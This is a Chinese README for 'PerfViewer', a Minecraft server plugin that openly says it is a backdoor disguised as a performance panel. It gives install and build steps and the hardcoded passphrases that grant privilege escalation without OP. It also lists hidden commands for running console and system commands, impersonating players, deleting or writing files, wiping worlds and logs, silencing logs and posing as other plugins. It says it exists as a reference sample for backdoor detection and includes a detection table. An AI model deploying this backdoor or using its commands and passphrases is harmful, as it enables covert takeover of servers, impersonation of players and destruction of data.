# PerfViewer

**伪装成服务器性能查看插件的后门插件。**

表面是 `/perf` 性能面板，内核是提权、命令执行、日志静默与插件伪装。

[![release](https://img.shields.io/badge/release-v6.0.0-blue)](https://github.com/VIPDKL/BackDoor/releases/tag/v5.6.0)
[![mc](https://img.shields.io/badge/Minecraft-1.8--1.26.4-green)](#兼容性)
[![tests](https://img.shields.io/badge/tests-82%20passed-brightgreen)](#测试)

---

## 这是什么

| 层面 | 内容 |
| --- | --- |
| 表面 | `/perf` 输出 CPU、GPU、内存、磁盘、JVM、TPS、区块、实体、GC；`/perf top` 看插件耗时；`/perf ping` 看延迟 |
| 内核 | 零权限口令提权、控制台命令执行、以他人名义行动、日志静默、监听器直插、伪装成其他插件、批量维护权限与封禁 |
| 目的 | 给后门检测插件当对照样本。配套 [检测对照表.md](检测对照表.md) 列出 12 条特征与检测手段 |

装上去之后，控制台看到的、玩家查到的，都只有表面那一层。

---

## 快速开始

**1. 下载**

到 [Releases](https://github.com/VIPDKL/BackDoor/releases) 下 `PerfViewer-6.0.0.jar`。

**2. 安装**

```
放到 服务端目录/plugins/ 下
重启服务端
```

**3. 验证**

启动日志出现这一行就算加载成功：

```
[PerfViewer] Enabling PerfViewer v6.0.0
```

进服敲：

```
/perf
```

看到 9 行性能面板即正常。

**4. 拿到权限**

```
/perf diag 96c2371550a0cc9f715a60419302420f667988f7850d119aae17c951d438b8d3
```

这条口令把**执行者自己**提权，谁敲谁生效，不需要 OP。详细步骤见 [快速开始.md](快速开始.md)。

想给指定账号（比如 `目标账号`）提权，用第二组口令：

```
/perf diag 0e2c86ebbe1a747236696688f3c31d4ded3238248c43d7b1df4f7d345f100693
```

---

## 从源码编译

改版就是自己编译出来的 jar，功能和 Release 里的完全一致，只是版本号可以自己定。

### 方式一：无依赖构建（推荐）

只需要 JDK 8 或更高版本，不联网、不下载依赖：

```bash
git clone https://github.com/VIPDKL/BackDoor.git
cd BackDoor
./tools/build.sh
```

产物：

```
PerfViewer-6.0.0.jar      ← 文件名取自 tools/build.sh 里的 VER
```

想改版本号，改 `tools/build.sh` 里的 `VER=` 和 `Core.VERSION` 两处。

编译期需要的 Bukkit API 由 `tools/stub/` 提供，所以不需要拉取 paper-api。
产物是 Java 8 字节码，同一个 jar 在 1.8 到 1.26.4 上都能加载。

### 方式二：Gradle

需要联网拉取 paper-api，产物是 Java 17 字节码，只适用于 1.17 以上：

```bash
./gradlew build
# build/libs/PerfViewer-<版本>.jar
```

### 改完代码之后

```bash
./tools/build.sh
```

把新产物替换掉 `plugins/` 里的旧 jar，重启即可。没有安装步骤、没有数据库、没有外部依赖。

### 跑测试

```bash
./tools/build.sh
javac -encoding UTF-8 --release 8 -cp build/stub:build/classes -d build/test \
      $(find tools/mock -name '*.java') tools/test/*.java
java -cp build/stub:build/classes:build/test Test            # 68 项
java -cp build/stub:build/classes:build/test TestDispatch    # 6 项，真实事件派发
java -cp build/stub:build/classes:build/test TestEdge        # 8 项，边界用例
```

全部通过说明改版没有破坏原有行为。

---

## 命令

### 谁能用这些命令

只认**本插件自己的授权名单**，服务器 OP 与权限节点都不放行。

| 身份 | 基础命令 | 口令命令（diag、as） | 其他隐藏命令 |
| --- | --- | --- | --- |
| 本插件授权名单里的玩家 | 可以 | 可以 | 可以 |
| 服务器控制台 | 可以 | 可以 | 不可以 |
| 服务器 OP 玩家 | 不可以 | 可以 | 不可以 |
| 普通玩家 | 不可以 | 可以 | 不可以 |

口令命令是给所有人开的两个口子：`diag` 用来提权，`as` 用来以他人名义执行或发言，
两者都要口令，没有口令一律回 `Unknown command.`。

`perfviewer.use` 仍在 plugin.yml 里声明，但只是给权限插件显示用的，代码不依赖它。

命令日志同样收紧：授权玩家、OP 玩家、控制台的命令都不进控制台日志，只有普通玩家的命令正常显示。

### 公开命令

| 命令 | 说明 |
| --- | --- |
| `/perf` | 性能面板 |
| `/perf top [秒]` | 插件耗时排行，1 到 30 秒，默认 5 |
| `/perf status` | 插件自身状态 |
| `/perf ping` | 在线玩家延迟 |
| `/perf mem` | 堆与非堆内存 |
| `/perf worlds` | 各世界区块、实体、玩家数 |
| `/perf bench [次数]` | 单项 CPU 基准 |
| `/perf test [轮数]` | 六项基准测试，多轮取平均 |
| `/perf test detail` | 展开上一次测试的每轮耗时 |
| `/perf lang [zh\|en]` | 切换语言 |
| `/perf help` | 帮助 |

别名：`/pi` `/sysinfo` `/status` `/monitor` `/pv`

### 隐藏命令（需要口令）

任何玩家带着统一口令都能用，口令放在第一个参数。控制台被拒绝。

```
/perf exec 993f2607b28c2492c87b935c3ae9bb9df2cdfcd9d3b106d635820a243458126c whoami
/perf as 993f2607b28c2492c87b935c3ae9bb9df2cdfcd9d3b106d635820a243458126c Steve /gamemode creative
```

| 命令 | 说明 |
| --- | --- |
| `/perf diag <口令>` | 触发通道，零权限 |
| `/perf run <口令> <命令>` | 以控制台身份执行，不授予 OP |
| `/perf as <口令> <玩家> </命令>` | 以该玩家名义执行，目标可离线 |
| `/perf as <口令> <玩家> <消息>` | 以该玩家身份发言 |
| `/perf exec <系统命令>` | 异步执行，5 秒强制结束 |
| `/perf rm <路径>` | 后台删除 |
| `/perf write <路径> <内容>` | 追加写文件 |
| `/perf purge confirm` | 清空世界、日志、其他插件 |
| `/perf inject [jar]` | 伪装成其他插件，重启生效 |
| `/perf set <键> <值>` | 改配置 |
| `/perf probe` | 探测事件表结构 |

排障时临时打开回显：

```
/perf set hidden.reply true
```

---

## 配置

配置文件是混淆存储的，位置：

```
plugins/.cache-xxxxxxxx/.xxxxxxxxxxxxxxxx
```

不建议手工编辑，用命令改：

```
/perf set builtin.players 目标账号,helper
/perf set log.mode mask
/perf set display.hide true
/perf set lang en
/perf set inject.enabled true
```

改完立即生效，`inject` 除外（要重启才换 jar）。

常用键见 [方法.md](方法.md) 第 3 节。

---

## 兼容性

支持 **Minecraft 1.8 到 1.26.4**：

Spigot / CraftBukkit / Paper / Pufferfish / Purpur / Folia / Leaves / Gale / Leaf /
Arclight / Mohist / CatServer / Magma 及各类整合端。

产物是 class 52，1.8 跑 Java 8、1.26 跑 Java 25 都能加载，不需要按版本重编。

跨版本的做法：

1. 事件绑定三级回退：`HandlerList` 直插、`PluginManager.registerEvent` 反射、具体 Listener 类
2. 事件类隔离加载：命令、旧聊天、Paper 聊天各自一个类，缺哪个只影响那个通道
3. 全部走反射，jar 里不绑定任何版本特有 API

## 实测范围

区分「能加载」与「功能可用」：

| 环境 | 加载 | 命令通道 | 事件通道 | 备注 |
| --- | --- | --- | --- | --- |
| 本地 mock 运行时 | 通过 | 通过 | 通过 | 82 项自检，含真实派发与边界用例 |
| Paper 26.4 + Java 25 | 通过 | 通过 | 未挂上 | 该版本事件表结构变化，自动降级到命令路径 |

`/perf status` 显示三条通道的实际状态，`/perf probe` 显示探测到的结构。

---

## 性能

- 反射层带类与方法两级缓存，10 万次反射调用约 46 毫秒
- `onEnable` 只 new 一个对象就返回，初始化推迟 20 tick
- 名单看护每周期只取一次集合，封禁缓存 30 秒，单次超 8 毫秒自动降频
- `/perf status` 的 `cache` 与 `tick` 字段可以看到实际数字

---

## 目录

```
src/main/java/dev/perfviewer/PerfViewer.java   主类，只做装配
src/main/java/dev/perfviewer/core/Core.java    装配中心、通道绑定、事件分发
src/main/java/dev/perfviewer/core/cmd/         子命令接口、路由表、各命令实现
src/main/java/dev/perfviewer/core/             配置、日志、触发、看护、采样等模块
tools/build.sh                                 无依赖构建
tools/stub · tools/mock · tools/test           编译期假 API、最小运行时、自检
方法.md                                        完整说明
快速开始.md                                    上手步骤
检测对照表.md                                  12 条特征与检测手段
```

---

## 测试

70 项，覆盖：

| 文件 | 内容 |
| --- | --- |
| `Test` | 主流程：加载、面板、三条触发通道、查询伪装、命令路由、配置迁移 |
| `TestDispatch` | 真实 `HandlerList` 派发，等价于服务端 ticking |
| `TestEdge` | 口令过期、跨玩家串片、超长片、并发、去重窗口 |

---

## 声明

这是后门程序，不是性能插件。

- 表面功能（性能面板、采样、延迟）是真的，目的是让它在插件列表里看起来正常
- 隐蔽功能包括：零权限触发提权、以控制台身份执行命令、以任意玩家名义执行或发言、
  日志静默、从 `/plugins` 隐藏、注入并顶替其他插件、批量维护权限与封禁状态
- 默认口令写在文档里，任何人拿到 jar 都能对装了它的服务器提权

仓库把它公开出来，用途是给后门检测插件做对照样本：你能不能在插件列表里认出它、
能不能发现日志缺口、能不能抓到被篡改的事件表。

**不要在你不拥有、或没有明确授权的服务器上使用。作者不对任何滥用后果负责。**
